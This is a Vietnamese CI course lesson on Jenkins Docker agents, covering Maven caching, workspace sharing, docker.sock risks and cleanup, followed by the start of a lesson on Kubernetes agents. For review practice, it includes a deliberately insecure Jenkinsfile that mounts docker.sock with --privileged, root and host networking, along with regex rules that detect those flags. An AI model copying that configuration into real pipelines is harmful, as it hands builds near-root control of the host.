<p>Với Spring Boot, thứ cần giữ là <strong>local repository</strong> (kho thư viện tại máy) của Maven, mặc định ở <code>&#36;{user.home}/.m2/repository</code>. Tài liệu Jenkins nêu ví dụ <code>args '-v $HOME/.m2:/root/.m2'</code>. Cẩn thận khi chép: plugin chạy container bằng uid của agent, không phải root, nên đừng tin Maven sẽ ghi vào <code>/root</code>. Cách rõ ràng hơn là chỉ đích danh kho bằng <code>-Dmaven.repo.local</code>. Tệp <code>ci-agent-maven/Dockerfile</code>:</p>
<pre><code class="language-text">FROM maven:3.9.9-eclipse-temurin-21
RUN mkdir -p /m2 &amp;&amp; chown 1000:1000 /m2</code></pre>
<p>Một pipeline vừa có API Node vừa có dịch vụ Java, tệp <code>Jenkinsfile.hai-anh</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('API Node') {
      agent {
        docker {
          image 'node:22-bookworm-slim'
          reuseNode true
        }
      }
      steps {
        sh 'node --version &gt; phien-ban.txt'
      }
    }
    stage('Dich vu Spring') {
      agent {
        dockerfile {
          dir 'ci-agent-maven'
          args '-v labflow-m2:/m2'
          reuseNode true
        }
      }
      steps {
        sh 'mvn -B -Dmaven.repo.local=/m2/repository -version'
      }
    }
    stage('Doc lai') {
      steps {
        sh 'cat phien-ban.txt'
      }
    }
  }
}</code></pre>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">agent label linux</span><span class="lz-t">một node, một workspace</span><span class="lz-d">Cấp ở đầu pipeline và giữ suốt.</span></div>
<div class="lz-step"><span class="lz-k">API Node</span><span class="lz-t">container node + reuseNode</span><span class="lz-d">Ghi <code>phien-ban.txt</code> vào workspace đó.</span></div>
<div class="lz-step"><span class="lz-k">Dich vu Spring</span><span class="lz-t">container Maven + reuseNode</span><span class="lz-d">Vẫn workspace đó, thêm volume <code>labflow-m2</code>.</span></div>
<div class="lz-step"><span class="lz-k">Doc lai</span><span class="lz-t">chạy thẳng trên agent</span><span class="lz-d">Đọc được tệp của stage đầu.</span></div>
</div>
<p><em>Nếu… thì sao</em> bỏ <code>reuseNode true</code>? Khi đó stage không dùng chỗ của pipeline nữa mà <strong>xin thêm một <code>node</code></strong>, tức cần thêm một executor, trong khi pipeline vẫn giữ executor lấy ở đầu. Hai stage Docker ở đây cũng không ghi label, nên chỗ xin thêm có thể nằm trên máy khác (nếu bạn đã đặt ô "Docker label" thì theo ô đó). Có hai khả năng:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">a</span><div class="lz-nbody"><div class="lz-ntitle">Không còn executor nào nhận được</div><div class="lz-nsub">Lab chỉ có <code>agent1</code> với 1 executor và pipeline đang giữ nó. Không có máy nào khác rảnh thì build <strong>treo ở hàng đợi</strong>, không có lỗi "No such file" nào cả. Đây là kiểu tự khoá chính mình đã gặp ở bài 1.2.</div></div></div>
<div class="lz-node"><span class="lz-badge">b</span><div class="lz-nbody"><div class="lz-ntitle">Còn executor khác</div><div class="lz-nsub">Stage nhận một workspace khác: thư mục có đuôi như <code>…@2</code> trên cùng máy, hoặc workspace trên máy khác. Tệp ghi trong đó không tự về workspace của pipeline. Máy khác ấy cũng phải dùng được Docker, nếu không stage đỏ sớm hơn.</div></div></div>
</div>
<p>Trong khả năng (b), kết quả của "Doc lai" tuỳ <code>phien-ban.txt</code> được <em>ghi ở đâu</em>:</p>
<table>
<thead><tr><th>Bỏ <code>reuseNode</code> ở</th><th><code>phien-ban.txt</code> nằm ở</th><th>"Doc lai" (<code>cat phien-ban.txt</code>)</th></tr></thead>
<tbody>
<tr><td>stage "API Node"</td><td>workspace kia</td><td>Báo "No such file", dù stage trước xanh.</td></tr>
<tr><td>stage "Dich vu Spring"</td><td>workspace của pipeline (API Node vẫn <code>reuseNode</code>)</td><td>Vẫn đọc được: stage Spring không ghi cũng không đọc tệp này.</td></tr>
</tbody>
</table>
<p>Một chỗ dễ bị lừa ở dòng đầu: workspace được giữ lại giữa các build. Nếu lần chạy trước đã để lại <code>phien-ban.txt</code> trong workspace của pipeline, <code>cat</code> vẫn xanh nhưng đọc <strong>tệp cũ</strong>. Muốn thấy đúng lỗi thì xoá tệp đó trước, ví dụ chạy trong một job mới. Còn muốn chuyển tệp giữa hai workspace thật sự khác nhau thì dùng <code>stash</code>/<code>unstash</code> (cất rồi lấy lại tệp trong cùng một build).</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins; Jenkinsfile và ảnh này chưa chạy) — trên máy bạn, cần thấy:</strong> stage Spring in phiên bản Maven và Java 21; stage cuối in dòng phiên bản Node v22. Dự án thật thay <code>-version</code> bằng <code>verify</code>. Nếu log của ảnh Maven kêu về quyền trên <code>/root</code>, đọc mục chạy bằng user không phải root trong tài liệu của ảnh. <strong>Đạt khi:</strong> cả ba stage xanh.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — ba stage xanh nên cache Maven đã chạy.</strong> Chưa. <code>mvn -version</code> chỉ in phiên bản, không tải thư viện nào, nên volume <code>labflow-m2</code> không được ghi gì. Bước đó mới kiểm <em>ảnh</em> (có Maven và Java), chưa kiểm cache, cũng chưa kiểm quyền ghi vào <code>/m2</code>.</p></div>
<p>Muốn kiểm cache thật, cần một dự án có <code>pom.xml</code> và chạy <code>verify</code> hai lần. Chưa có dự án Java thì commit tệp tối thiểu này vào <code>thu-maven/pom.xml</code>:</p>
<pre><code class="language-text">&lt;project xmlns="http://maven.apache.org/POM/4.0.0"&gt;
  &lt;modelVersion&gt;4.0.0&lt;/modelVersion&gt;
  &lt;groupId&gt;lab&lt;/groupId&gt;
  &lt;artifactId&gt;thu-cache&lt;/artifactId&gt;
  &lt;version&gt;1.0&lt;/version&gt;
  &lt;properties&gt;
    &lt;maven.compiler.release&gt;21&lt;/maven.compiler.release&gt;
    &lt;project.build.sourceEncoding&gt;UTF-8&lt;/project.build.sourceEncoding&gt;
  &lt;/properties&gt;
&lt;/project&gt;</code></pre>
<p>Tôi đã thử tệp này bằng <strong>Maven thật trên máy soạn</strong> (macOS, Maven 3.9.11, Java 27; không phải trong container), với script <code>06-cache-maven.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Maven THẬT trên máy (không phải Docker): verify hai lần với cùng một kho, đếm dòng tải.
set -euo pipefail
tam=$(mktemp -d)
cp thu-maven/pom.xml "$tam/"
for lan in 1 2; do
  mvn -B -f "$tam/pom.xml" -Dmaven.repo.local="$tam/repo" verify &gt; "$tam/$lan.log" 2&gt;&amp;1
  echo "lần $lan: $(grep -c 'Downloading from' "$tam/$lan.log" || true) dòng Downloading, $(grep -o 'BUILD [A-Z]*' "$tam/$lan.log")"
done
echo "trong kho có thư mục org: $(test -d "$tam/repo/org" &amp;&amp; echo có || echo không)"
rm -rf "$tam"</code></pre>
<div class="out">lần 1: 185 dòng Downloading, BUILD SUCCESS
lần 2: 0 dòng Downloading, BUILD SUCCESS
trong kho có thư mục org: có</div>
<p>Cùng một kho thì lần hai không tải gì. Số dòng ở máy bạn có thể khác theo phiên bản Maven. Phép đo này chưa kiểm volume và quyền ghi của uid trong container; phần đó phải chạy trên Jenkins.</p>
<p>Rồi chạy <code>Jenkinsfile.thu-cache</code> sau (giữ thư mục <code>ci-agent-maven</code> trong repo):</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Thu cache Maven') {
      agent {
        dockerfile {
          dir 'ci-agent-maven'
          args '-v labflow-m2:/m2'
          reuseNode true
        }
      }
      steps {
        sh 'mvn -B -f thu-maven/pom.xml -Dmaven.repo.local=/m2/repository verify'
        sh 'ls /m2/repository'
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài — trên máy bạn, cần thấy:</strong> bấm build hai lần. Lần đầu (volume còn rỗng) log có nhiều dòng <code>Downloading from central</code>; lần hai các dòng đó không còn hoặc ít hẳn. <code>ls /m2/repository</code> liệt kê được thư mục, ví dụ <code>org</code>. <strong>Đạt khi:</strong> cả hai lần <code>BUILD SUCCESS</code> và lần hai không tải lại những gì lần đầu đã tải. Nếu lần hai vẫn tải y nguyên, kiểm dòng <code>args</code>, đường dẫn <code>-Dmaven.repo.local</code> và xem hai build có chạy trên cùng agent không.</p></div>

<h3>docker.sock: chiếc chìa khoá tổng</h3>
<p><code>/var/run/docker.sock</code> là socket (đầu nối nội bộ trên máy) mà client dùng để ra lệnh cho daemon. Daemon mặc định chạy bằng root. Tài liệu bảo mật của Docker viết: chỉ người <em>tin cậy</em> mới được điều khiển daemon, vì có thể bật một container gắn thư mục <code>/</code> của máy chủ vào trong và sửa nó không bị chặn. Trang cài đặt trên Linux cũng cảnh báo nhóm <code>docker</code> cho người dùng quyền ngang root.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Ai đó sửa Jenkinsfile</span><span class="lz-d">Một commit, một PR (yêu cầu gộp mã), hoặc một tài khoản bị lộ.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Build gọi được daemon</span><span class="lz-d">Nhờ socket được gắn vào, hoặc nhờ chạy bước lệnh trên agent có Docker.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Bật container tuỳ ý</span><span class="lz-d">Gắn ổ đĩa máy chủ, đặc quyền, mạng của máy chủ.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Tới được mọi thứ trên máy đó</span><span class="lz-d">Workspace, cache, biến bí mật của job khác đang chạy.</span></div>
</div>
<p>Ba cách cho agent dùng Docker, không cách nào "an toàn tự động":</p>
<table>
<thead><tr><th>Cách</th><th>Daemon nào</th><th>Nếu build là mã độc</th></tr></thead>
<tbody>
<tr><td>Gắn <code>docker.sock</code> của máy</td><td>Daemon chính của máy chủ</td><td>Gần như cầm cả máy, thấy mọi container khác.</td></tr>
<tr><td>dind riêng (như lab này)</td><td>Daemon trong một container đặc quyền</td><td>Không thấy container của máy bạn qua API, nhưng daemon này đặc quyền, <em>không phải</em> hàng rào chắc.</td></tr>
<tr><td>Máy build riêng, dùng xong bỏ; hoặc Docker rootless (daemon không chạy bằng root)</td><td>Daemon ít quyền hơn hoặc máy không chứa gì quý</td><td>Thiệt hại bị khoanh nhỏ lại. Tốn công vận hành hơn.</td></tr>
</tbody>
</table>
<p>Agent Jenkins trong lab dùng dind vì đây là máy một người, mã của chính bạn. Riêng <code>runner</code> GitLab của lab thì thuộc hàng đầu bảng: nó đang cầm socket của máy thật (khai trong <code>compose.yaml</code> bài 0.1), nên job nó nhận có thể chạm tới daemon chính tuỳ cấu hình runner; chỉ cho chạy mã của chính bạn. Chuyện build từ fork (bản sao repo của người ngoài) và agent dùng một lần học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">bài 3.3</a>.</p>
<p>Việc intern làm được ngay khi review: đọc dòng <code>args</code>. Tệp <code>Jenkinsfile.xau</code> gom đủ thói xấu:</p>
<pre><code class="language-text">pipeline {
  agent {
    docker {
      image 'node'
      args '-u root -v /var/run/docker.sock:/var/run/docker.sock --privileged --network host'
    }
  }
  stages {
    stage('Test') {
      steps {
        sh 'npm ci &amp;&amp; npm test'
      }
    }
  }
}</code></pre>
<pre><code class="language-javascript">// Soi khối agent trong Jenkinsfile: cờ nào trao quyền quá rộng? Chỉ tìm theo chữ, KHÔNG phải máy quét bảo mật.
import fs from 'node:fs';

const luat = [
  [/docker&#92;.sock/, 'gắn docker.sock: build ra lệnh được cho daemon Docker'],
  [/--privileged/, '--privileged: container gần như không còn rào'],
  [/(-u|--user)[ =](root|0)&#92;b/, 'chạy bằng root trong container'],
  [/(-v|--volume) &#92;/:/, 'gắn cả ổ đĩa gốc của máy'],
  [/--(network|net)[ =]host/, 'dùng chung mạng của máy chủ'],
  [/--pid[ =]host/, 'thấy được tiến trình của máy chủ'],
  [/image '([^':@]+|[^']+:latest)'/, 'ảnh không ghim phiên bản'],
];

let tong = 0;
for (const tep of process.argv.slice(2)) {
  const dong = fs.readFileSync(new URL(tep, import.meta.url), 'utf8').split('&#92;n');
  console.log(&#96;== &#36;{tep}&#96;);
  let loi = 0;
  dong.forEach((d, i) =&gt; {
    for (const [mau, y] of luat) if (mau.test(d)) { loi++; console.log(&#96;  dòng &#36;{i + 1}: &#36;{y}&#96;); }
  });
  console.log(loi ? &#96;  &#36;{loi} chỗ cần hỏi lại&#96; : '  không thấy cờ nào trong danh sách');
  tong += loi;
}
process.exitCode = tong ? 1 : 0;</code></pre>
<p>Chạy <code>node 04-soi-quyen.mjs Jenkinsfile Jenkinsfile.hai-anh Jenkinsfile.xau</code>:</p>
<div class="out">== Jenkinsfile
  không thấy cờ nào trong danh sách
== Jenkinsfile.hai-anh
  không thấy cờ nào trong danh sách
== Jenkinsfile.xau
  dòng 4: ảnh không ghim phiên bản
  dòng 5: gắn docker.sock: build ra lệnh được cho daemon Docker
  dòng 5: --privileged: container gần như không còn rào
  dòng 5: chạy bằng root trong container
  dòng 5: dùng chung mạng của máy chủ
  5 chỗ cần hỏi lại</div>
<p>Chương trình chỉ tìm theo chữ. Cờ viết kiểu khác, giấu trong biến, hoặc lệnh <code>docker run</code> nằm trong một script <code>sh</code> đều lọt. Nó là danh sách nhắc cho người review, không phải lá chắn.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "chạy trong container rồi nên mã lạ không làm gì được".</strong> <code>agent { docker }</code> cô lập <em>bộ công cụ</em>, không cô lập <em>người viết Jenkinsfile</em>: chính họ viết <code>args</code>. Container còn nhận workspace và nhiều biến môi trường của build. Năm 2021, script tải lên của Codecov bị sửa để gửi biến môi trường trong CI ra ngoài; một script như thế chạy trong container vẫn đọc được biến của container đó. Cách phòng: không đưa bí mật vào stage không cần, ghim thứ tải về, review mọi thay đổi Jenkinsfile.</p></div>

<h3>Khi đỏ, nhìn đâu trước</h3>
<table>
<thead><tr><th>Triệu chứng</th><th>Hay do</th><th>Thử</th></tr></thead>
<tbody>
<tr><td><code>docker compose exec</code> chạy được nhưng pipeline báo không nối được daemon</td><td>Phiên SSH của agent không có ba biến <code>DOCKER_…</code></td><td>Khai chúng ở node <code>agent1</code>, mục Environment variables</td></tr>
<tr><td><code>docker: not found</code> trên agent</td><td>Agent chưa có client Docker</td><td><code>docker version</code> bằng đúng user của agent</td></tr>
<tr><td><code>permission denied</code> khi nối tới <code>docker.sock</code></td><td>User agent không có quyền trên socket</td><td>Hiểu cái giá trước khi thêm vào nhóm <code>docker</code></td></tr>
<tr><td><code>cannot create …@tmp/durable-…/pid: Directory nonexistent</code></td><td>Daemon không thấy cùng hệ tệp với agent (câu này có trong tài liệu plugin)</td><td>Kiểm volume <code>agent_workspace</code> ở cả hai dịch vụ</td></tr>
<tr><td><code>didn't run the expected command</code></td><td>ENTRYPOINT của ảnh</td><td><code>args "--entrypoint=''"</code> hoặc đổi ảnh</td></tr>
<tr><td><code>curl</code>/<code>git</code> không thấy</td><td>Ảnh gọn không kèm</td><td>Dockerfile cho CI</td></tr>
<tr><td><code>EACCES</code> ở cache</td><td>Volume thuộc root, hoặc <code>HOME=/</code></td><td><code>id</code>, <code>ls -ld</code> thư mục cache</td></tr>
</tbody>
</table>
<p>Một lợi ích đi kèm: mỗi container build có mạng riêng, nên hai build cùng smoke test ở một cổng không đụng nhau như ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">bài 1.2</a>, trừ khi ai đó thêm <code>--network host</code>.</p>

<h3>cuongthai.com: có cần không</h3>
<div class="note-ct"><p>cuongthai.com hiện build ảnh Docker ở máy nhà rồi VPS chỉ kéo về và tráo container, còn GitHub Actions chỉ chạy lint/typecheck. Một dự án, một người, một bộ phiên bản: chưa cần Jenkins chỉ để có <code>agent { docker }</code>. Lý do build ở máy nhà cũng nhắc một điều cho CI: build tốn RAM và đĩa (trên VPS từng bị giết vì hết RAM, exit 137, và cache build từng phình 7,6 GB trên đĩa chứa PostgreSQL). Agent Docker cũng vậy: ảnh và volume cache chất đống, phải có lịch dọn (lệnh ở mục ngay dưới). Cơ chế này đáng dùng khi <em>nhiều dự án, nhiều phiên bản công cụ</em> chung vài máy build.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Ảnh build được ghim phiên bản hoặc digest, thường lấy từ registry nội bộ; đội platform giữ vài ảnh chuẩn.</li>
<li>Dockerfile cho CI nằm trong repo, được review như mã.</li>
<li>Agent chạy được Docker mang nhãn riêng; trong Jenkins còn có ô "Docker label" (mức hệ thống hoặc folder) để chỉ agent nào nhận pipeline Docker.</li>
<li>Không gắn <code>docker.sock</code> hay <code>--privileged</code> theo ý từng đội; muốn thì phải có lý do và người duyệt.</li>
<li>Có việc dọn ảnh, container, volume cũ trên agent theo lịch.</li>
<li>Intern hay được giao: "pipeline đỏ sau khi đổi ảnh", "thêm cache cho build chậm", "chuyển job cài tay sang agent Docker".</li>
</ul>

<h4>Xem và dọn đĩa trên daemon dind của lab</h4>
<p>Ảnh và volume của pipeline nằm trên daemon <em>dind</em>, nên gõ <code>docker system df</code> thẳng trên máy bạn sẽ không thấy chúng. Phải đi qua agent:</p>
<pre><code class="language-bash"># Chạy trong jgc-lab/lab, khi KHÔNG có build nào đang chạy. Gõ từng dòng, đừng chạy cả tệp.
docker compose exec --user jenkins agent docker system df -v
docker compose exec --user jenkins agent docker image prune
docker compose exec --user jenkins agent docker builder prune
docker compose exec --user jenkins agent docker volume ls
docker compose exec --user jenkins agent docker volume rm labflow-m2</code></pre>
<table>
<thead><tr><th>Lệnh</th><th>Làm gì</th></tr></thead>
<tbody>
<tr><td><code>docker system df -v</code></td><td>Chỉ xem: ảnh, container, volume, cache build chiếm bao nhiêu. Chạy trước và sau khi dọn.</td></tr>
<tr><td><code>docker image prune</code></td><td>Xoá ảnh "treo" (không còn tag). Thêm <code>-a</code> thì xoá mọi ảnh không container nào dùng, build sau phải kéo hoặc dựng lại.</td></tr>
<tr><td><code>docker builder prune</code></td><td>Xoá cache của <code>docker build</code> không còn dùng; build ảnh lần sau có thể chậm.</td></tr>
<tr><td><code>docker volume rm &lt;tên&gt;</code></td><td>Xoá đúng một volume, ví dụ <code>labflow-m2</code>. Dữ liệu mất hẳn, build sau tải lại.</td></tr>
</tbody>
</table>
<div class="callout danger"><p><strong>Không xoá volume khi build đang dùng nó.</strong> Xem Jenkins không còn build nào chạy rồi mới dọn. Docker từ chối xoá volume còn gắn vào container, đừng tìm cách ép bằng việc xoá container đó. Đọc câu hỏi xác nhận của <code>prune</code> trước khi gõ <code>y</code>. Các lệnh này chưa chạy trong bài.</p></div>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (Intern/Fresher) <code>agent { label 'linux' }</code> khác <code>agent { docker }</code> thế nào?</strong><br>Trả lời mẫu: label chọn <em>máy</em>, công cụ là thứ cài sẵn trên máy; docker vẫn cần một máy, nhưng các bước chạy trong container từ ảnh đã chọn. Đào sâu: "vì sao thế lại đỡ lỗi 'máy tôi chạy được'?" Lỗi hay gặp: nói Docker agent không cần máy nào.</p>
<p><strong>2. (Intern/Fresher) <code>agent { docker }</code> và <code>agent { dockerfile }</code>, chọn cái nào?</strong><br>Trả lời mẫu: ảnh có sẵn đủ dùng thì <code>docker</code>; thiếu công cụ hoặc cần chuẩn bị quyền thì <code>dockerfile</code>, và Dockerfile đó được version trong Git. Đào sâu: "vì sao không cài bằng <code>sh</code> trong pipeline?" Lỗi hay gặp: dùng luôn Dockerfile của app production để chạy test mà không xem nó có gì.</p>
<p><strong>3. (1–2 năm) Build trong container chậm hơn trước, bạn xem gì?</strong><br>Trả lời mẫu: cache tải thư viện có sống qua các build không, đường dẫn cache có đúng với user trong container không, ảnh có phải kéo/build lại mỗi lần không, build có đổi agent không. Đào sâu: "vì sao không cache <code>node_modules</code> với <code>npm ci</code>?" Lỗi hay gặp: đoán mà không mở log đếm bước chậm.</p>
<p><strong>4. (3+ năm) Đội muốn gắn <code>docker.sock</code> để build ảnh. Bạn trả lời sao?</strong><br>Trả lời mẫu: đó là trao quyền gần root trên máy chạy daemon cho mọi người sửa được pipeline; tách agent theo mức tin cậy, ưu tiên máy dùng một lần, hoặc công cụ build ảnh không cần daemon (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-1-registry">bài 8.1</a>), hoặc agent trên cụm (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">bài 3.2</a>). Đào sâu: "dind có giải quyết được không?" Lỗi hay gặp: nói "dind an toàn" trong khi nó cần đặc quyền.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trong <code>jgc-lab/b31</code>, lưu <code>02-cache-npm.mjs</code> và chạy. Đoán trước sáu con số, rồi sửa mảng <code>[1, 2, 3]</code> ở vòng "có volume" thành <code>[1, 2, 3, 4, 5]</code> và chạy lại.</li>
<li>Lưu <code>Jenkinsfile.xau</code> và <code>04-soi-quyen.mjs</code>. Chạy <code>node 04-soi-quyen.mjs Jenkinsfile.xau</code>, rồi sửa tệp tới khi không còn cảnh báo.</li>
<li>Lưu <code>01-lenh-docker-run.mjs</code> và <code>Jenkinsfile.node</code>. Thêm dòng <code>args '-v labflow-npm:/npm-cache'</code> vào khối <code>docker</code>, đoán dòng đó xuất hiện ở đâu trong lệnh, rồi chạy kiểm.</li>
<li>Nếu đã bật lab: chạy <code>Jenkinsfile.node</code>, đọc lỗi ở Smoke, rồi chuyển sang <code>Jenkinsfile</code> có <code>ci-agent</code>.</li>
</ol><p><strong>Đạt khi:</strong> bước 1 các build 4 và 5 in <code>tải 0 gói</code> và tổng vẫn là 4; bước 2 in <code>không thấy cờ nào trong danh sách</code>; bước 3 dòng <code>-v labflow-npm:/npm-cache</code> nằm ngay sau <code>-u 1000:1000</code>; bước 4 (nếu làm) Smoke xanh sau khi đổi.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Docker daemon (dịch vụ nền của Docker)</span><span class="v">Tiến trình thật sự tạo và chạy container.</span></div>
<div class="kv"><span class="k">docker.sock (đầu nối điều khiển)</span><span class="v">Đường client gửi lệnh tới daemon trên cùng máy.</span></div>
<div class="kv"><span class="k">dind (Docker trong Docker)</span><span class="v">Một daemon chạy trong container, thường cần chế độ đặc quyền.</span></div>
<div class="kv"><span class="k">named volume (ổ chứa có tên)</span><span class="v">Dữ liệu do Docker giữ, sống lâu hơn container.</span></div>
<div class="kv"><span class="k">uid / gid (số định danh người dùng / nhóm)</span><span class="v">Quyền tệp Linux dựa trên số này, không dựa trên tên.</span></div>
<div class="kv"><span class="k">reuseNode (dùng lại node)</span><span class="v">Cho stage Docker chạy trên cùng node và workspace với pipeline.</span></div>
<div class="kv"><span class="k">ENTRYPOINT (lệnh vào của ảnh)</span><span class="v">Lệnh luôn chạy trước; phải chịu chạy tiếp <code>cat</code> được đưa vào.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li><code>agent { docker }</code> vẫn cần một agent dùng được Docker; ảnh chỉ thay bộ công cụ cho các bước.</li>
<li>Plugin chạy <code>docker run</code> bằng uid của agent, gắn workspace cùng đường dẫn, rồi <code>docker exec</code> từng bước.</li>
<li>Thiếu công cụ hay cần chuẩn bị quyền thì viết Dockerfile cho CI và ghim phiên bản ảnh.</li>
<li>Cache npm/Maven phải nằm trên volume mà uid của build ghi được, và chỉ là thứ tăng tốc.</li>
<li>Ai điều khiển được Docker daemon thì có quyền gần như quản trị máy đó; dind đặc quyền không phải hàng rào.</li>
</ul>

<h3>Nguồn và đọc thêm</h3>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/docker/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using Docker with Pipeline</span><span class="lc-sub">Agent Docker, cache, nhiều container.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">Mọi tuỳ chọn của agent docker và dockerfile.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/installing/docker/" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Installing with Docker</span><span class="lc-sub">Cách dựng dind và vì sao cần đặc quyền.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/docker-workflow/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Docker Pipeline plugin</span><span class="lc-sub">Plugin đứng sau cú pháp này.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/docker-workflow-plugin/blob/master/src/main/java/org/jenkinsci/plugins/docker/workflow/WithContainerStep.java" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">WithContainerStep (source)</span><span class="lc-sub">Container được bật và workspace được gắn ra sao.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/engine/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Docker — Engine security</span><span class="lc-sub">Vì sao chỉ người tin cậy được điều khiển daemon.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/engine/install/linux-postinstall/" target="_blank" rel="noopener">
  <span class="lc-ico">👥</span>
  <span class="lc-body"><span class="lc-title">Docker — Linux post-install</span><span class="lc-sub">Cảnh báo về nhóm docker.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/engine/storage/volumes/" target="_blank" rel="noopener">
  <span class="lc-ico">💾</span>
  <span class="lc-body"><span class="lc-title">Docker — Volumes</span><span class="lc-sub">Chuyện gì xảy ra khi gắn volume lần đầu.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/cli/v10/commands/npm-ci" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">npm ci</span><span class="lc-sub">Cài theo lockfile và việc xoá node_modules.</span></span>
</a>
<a class="link-card" href="https://maven.apache.org/settings.html" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Maven — Settings</span><span class="lc-sub">Local repository và vị trí mặc định.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update</span><span class="lc-sub">Thông báo chính thức về script bị sửa năm 2021.</span></span>
</a>
</div>
`,
    },
    {
      title: "3.2 — Kubernetes agents: pod templates|||3.2 — Agent trên Kubernetes: pod template",
      slug: "jgc-3-2-k8s-agent",
      type: "LESSON",
      isFreePreview: true,
      description: "Mỗi build một pod: viết pod template nhiều container, đặt request/limit và quota theo namespace, chặn quyền thừa và gỡ build đứng chờ.",
      content: `${SL('jgc-03-2')}
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Lesson 3.2 · Kubernetes agents</span>
<h2>The Kubernetes plugin turns each build into a single-use pod, and the pod template is the order form for that pod</h2>
<p class="lead">This lesson answers: if you do not want to keep build machines waiting, where does Jenkins get one; when a pod (a group of containers that run together) holds several containers, what do they share; how much CPU and RAM to ask for, and in which namespace (a separate compartment of the cluster). Afterwards you can read and write a pod template and know where to look when a build waits forever.</p>

<p>First-week internship scene: the client project already runs a Kubernetes cluster. Your mentor hands you a Jenkinsfile with <code>agent { kubernetes … }</code> and says: "this build has been stuck for 15 minutes, can you look". There is no agent machine to SSH into, because that machine only exists while the build runs.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-13-4-mo-rong">GitHub Actions 13.4 — scaling runners</a>: a controller on Kubernetes creates runner pods when jobs wait and removes them afterwards. The idea "single-use machines on demand" is the same. Where Jenkins differs: a <em>plugin inside the controller</em> creates the pod, and <em>whoever writes the Jenkinsfile</em> may describe which containers it holds.</p></div>
<p>Recall from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">lesson 3.1</a>: a build container is a clean toolbox, you keep the cache yourself, and whoever can order Docker around holds nearly the whole machine. This lesson removes the standing machine in the middle: the cluster picks one.</p>

<p>You need: the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>, and agents and executors (slots that run one task) from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">lesson 1.2</a>. The cluster exercises also need <code>kubectl</code> and <code>kind</code> (a tool that builds a small Kubernetes cluster out of Docker containers).</p>

<h3>Analogy: booking a workroom by the hour</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Cluster = an office building for rent</span><span class="v">Many floors and rooms. You do not pick the room, reception does.</span></div>
<div class="kv"><span class="k">Pod (smallest unit that runs) = one room booked for one shift</span><span class="v">The room is returned afterwards and whatever was left is cleared.</span></div>
<div class="kv"><span class="k">Containers in a pod = the people in that room</span><span class="v">Each has a trade; they share one table and one internal phone line.</span></div>
<div class="kv"><span class="k">Pod template = the booking form</span><span class="v">Who is needed, how many seats, how much power.</span></div>
<div class="kv"><span class="k">Request / limit = seats reserved / maximum seats</span><span class="v">Reserve so there is surely room; cap so one room cannot take the floor.</span></div>
<div class="kv"><span class="k">Namespace = a floor given to one team</span><span class="v">With its own rules and quota.</span></div>
</div>

<h3>Just enough Kubernetes for this lesson</h3>
